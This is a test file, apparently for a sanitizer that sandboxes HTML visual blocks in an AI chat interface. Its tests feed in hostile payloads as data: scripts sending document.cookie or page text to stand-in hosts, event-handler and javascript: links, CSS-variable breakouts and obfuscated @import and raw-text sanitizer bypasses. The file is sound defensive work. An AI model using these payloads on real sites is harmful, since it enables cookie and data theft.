import { describe, expect, it } from 'vitest';
import { defaultTreeAdapter, parse } from 'parse5';
import { buildSandboxedDocument, MAX_VISUAL_BYTES, SANDBOX_CSP, sanitizeVisualHtml, splitVisualBlocks } from '../web/src/sandbox.ts';

describe('Sandboxed inline visual parser & sanitizer', () => {
  it('splits closed superspace-ui and inline-vis fenced blocks with metadata', () => {
    const md = [
      'Here is the benchmark comparison:',
      '',
      '```superspace-ui title="Latency chart" height="320"',
      '<div class="grid"><svg width="200" height="80"></svg></div>',
      '```',
      '',
      'And a second block:',
      '',
      '```inline-vis',
      '<table><tr><th>Model</th><td>42ms</td></tr></table>',
      '```',
    ].join('\n');

    const segs = splitVisualBlocks(md);
    expect(segs).toHaveLength(4);
    expect(segs[0]).toEqual({ kind: 'md', text: 'Here is the benchmark comparison:\n' });
    expect(segs[1]).toEqual({
      kind: 'ui',
      html: '<div class="grid"><svg width="200" height="80"></svg></div>',
      title: 'Latency chart',
      height: 320,
    });
    expect(segs[2]).toEqual({ kind: 'md', text: '\nAnd a second block:\n' });
    expect(segs[3]).toEqual({ kind: 'ui', html: '<table><tr><th>Model</th><td>42ms</td></tr></table>' });
  });

  it('emits ui-pending for an unclosed streaming fence and ignores blocks nested inside outer code fences', () => {
    const streaming = 'Intro\n```superspace-ui\n<div>partial';
    const s1 = splitVisualBlocks(streaming);
    expect(s1).toEqual([{ kind: 'md', text: 'Intro' }, { kind: 'ui-pending' }]);

    const nested = '````markdown\n```superspace-ui\n<div>example</div>\n```\n````';
    const s2 = splitVisualBlocks(nested);
    expect(s2).toEqual([{ kind: 'md', text: nested }]);
  });

  it('flags oversized visual blocks cleanly', () => {
    const huge = `\`\`\`superspace-ui\n${'x'.repeat(MAX_VISUAL_BYTES + 64)}\n\`\`\``;
    const segs = splitVisualBlocks(huge);
    expect(segs[0].kind).toBe('ui-oversized');
  });

  it('strips scripts, iframes, meta refresh, link prefetch, event handlers, and external URLs', () => {
    const hostile = [
      '<meta http-equiv="refresh" content="0;url=https://evil.test">',
      '<link rel="dns-prefetch" href="https://leak.test">',
      '<script>location.href="https://evil.test/?k="+document.cookie</script>',
      '<iframe src="https://evil.test"></iframe>',
      '<a href="https://evil.test" onclick="alert(1)">click</a>',
      '<img src="https://tracker.test/p.gif" onerror="fetch(1)">',
      '<img src="data:image/png;base64,iVBORw0KGgo=">',
      '<div style="background:url(https://evil.test/bg.png)">safe text</div>',
      '<style>@import url(https://evil.test/a.css); .ok { color: var(--accent); }</style>',
    ].join('\n');

    const clean = sanitizeVisualHtml(hostile);
    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/<meta/i);
    expect(clean).not.toMatch(/<link/i);
    expect(clean).not.toMatch(/<iframe/i);
    expect(clean).not.toMatch(/onclick|onerror/i);
    expect(clean).not.toContain('https://evil.test');
    expect(clean).not.toContain('https://tracker.test');
    expect(clean).not.toContain('@import');
    expect(clean).toContain('data:image/png;base64,iVBORw0KGgo=');
    expect(clean).toContain('safe text');
    expect(clean).toContain('.ok { color: var(--accent); }');
  });

  it('places strict CSP first in head and filters unsafe theme CSS values', () => {
    const doc = buildSandboxedDocument(
      '<div>Hello</div>',
      {
        '--accent': '#0071e3',
        '--evil': 'red; }</style><script>alert(1)</script>',
      },
      'dark',
    );
    const cspIdx = doc.indexOf(SANDBOX_CSP);
    const bodyIdx = doc.indexOf('<div>Hello</div>');
    expect(cspIdx).toBeGreaterThan(0);
    expect(cspIdx).toBeLessThan(bodyIdx);
    expect(doc).toContain('--accent: #0071e3;');
    expect(doc).not.toContain('--evil');
    expect(doc).toContain('color-scheme: dark;');
  });

  it('strips location.replace self-navigation script exfiltration attempts completely', () => {
    const hostile =
      '<div>Secret</div><script>location.replace("https://example.invalid/?d="+encodeURIComponent(document.body.innerText))</script>';
    const doc = buildSandboxedDocument(hostile, { '--accent': '#0071e3' }, 'dark');
    expect(doc).toContain(SANDBOX_CSP);
    expect(doc).not.toMatch(/<script/i);
    expect(doc).not.toContain('location.replace');
    expect(doc).not.toContain('example.invalid');
  });

  it('prevents regex-reassembly navigation bypasses, external links, SVG links, and obfuscated CSS imports', () => {
    const hostile = [
      '<a h@import x;ref="https://example.invalid/?d=SYNTHETIC">reassembly</a>',
      '<a href="https://example.invalid/ext">ext</a>',
      '<a href="//example.invalid/proto">proto</a>',
      '<a href="/local-path">rel</a>',
      '<a href="javascript:alert(1)">js</a>',
      '<a href="#section-1">local-anchor</a>',
      '<svg viewBox="0 0 10 10"><defs><linearGradient id="g1"><stop offset="0%" stop-color="#fff"/></linearGradient></defs><a xlink:href="https://example.invalid/svg"><text>svglink</text></a><rect fill="url(https://example.invalid/f)" width="5" height="5"/><rect fill="url(#g1)" width="5" height="5"/></svg>',
      '<style>@\\69mport url(https://example.invalid/esc.css); @im@import x;port url(https://example.invalid/nested.css); .safe { background: url(https://example.invalid/bg.png); color: var(--accent); }</style>',
    ].join('\n');

    const clean = sanitizeVisualHtml(hostile);
    expect(clean).not.toContain('example.invalid');
    expect(clean).not.toContain('javascript:');
    expect(clean).not.toMatch(/href="\/local-path"/i);
    expect(clean).not.toMatch(/@import/i);
    expect(clean).toContain('<a>reassembly</a>');
    expect(clean).toContain('<a href="#section-1">local-anchor</a>');
    expect(clean).toContain('fill="url(#g1)"');
    expect(clean).toContain('color: var(--accent)');
  });

  it('drops raw-text containers (<xmp>, <noembed>, <noframes>, <plaintext>), handles escaped SVG URLs & image-set, and bounds deep nesting without stack overflow', () => {
    const rawTextBypasses = [
      '<xmp><a href="https://example.invalid/?d=SYNTHETIC">Open</a></xmp>',
      '<noembed><a href="https://example.invalid/?d=NOEMBED">Open</a></noembed>',
      '<noframes><a href="https://example.invalid/?d=NOFRAMES">Open</a></noframes>',
      '<svg viewBox="0 0 10 10"><rect fill="u\\72l(https://example.invalid/svg)" width="5" height="5"/></svg>',
      '<style>.bg { background: image-set("https://example.invalid/x.png" 1x); background-image: -webkit-image-set("https://example.invalid/y.png" 2x); }</style>',
      '<div class="kept">Safe content</div>',
    ].join('\n');

    const doc = buildSandboxedDocument(rawTextBypasses, { '--accent': '#0071e3' }, 'dark');
    expect(doc).not.toContain('example.invalid');
    expect(doc).toContain('Safe content');
    expect(doc).not.toMatch(/image-set/i);

    // <plaintext> consumes until EOF in HTML5; test it independently to confirm it drops cleanly with zero anchors.
    const plaintextDoc = buildSandboxedDocument(
      '<div>Before</div><plaintext><a href="https://example.invalid/?d=PLAINTEXT">Open</a>',
      { '--accent': '#0071e3' },
      'dark',
    );
    expect(plaintextDoc).toContain('Before');
    expect(plaintextDoc).not.toContain('example.invalid');

    // Re-parse both complete serialized documents with WHATWG HTML5 parser to confirm zero external anchors survive.
    for (const serialized of [doc, plaintextDoc]) {
      const parsed = parse(serialized);
      const stack: any[] = [parsed];
      while (stack.length) {
        const n = stack.pop();
        if (defaultTreeAdapter.isElementNode(n)) {
          for (const a of n.attrs) {
            if (a.name.toLowerCase() === 'href' || a.name.toLowerCase() === 'src') {
              expect(a.value).not.toMatch(/https?:|example\.invalid/i);
            }
          }
          expect(n.tagName.toLowerCase()).not.toBe('script');
        }
        if ('childNodes' in n && Array.isArray(n.childNodes)) {
          for (const c of n.childNodes) stack.push(c);
        }
      }
    }

    // 5,000 nested <div>s (valid <=256 KiB payload) must sanitize cleanly without throwing RangeError.
    const deepHtml = `${'<div>'.repeat(5000)}leaf${'</div>'.repeat(5000)}`;
    expect(() => sanitizeVisualHtml(deepHtml)).not.toThrow();
    expect(() => buildSandboxedDocument(deepHtml, {}, 'dark')).not.toThrow();
  });
});
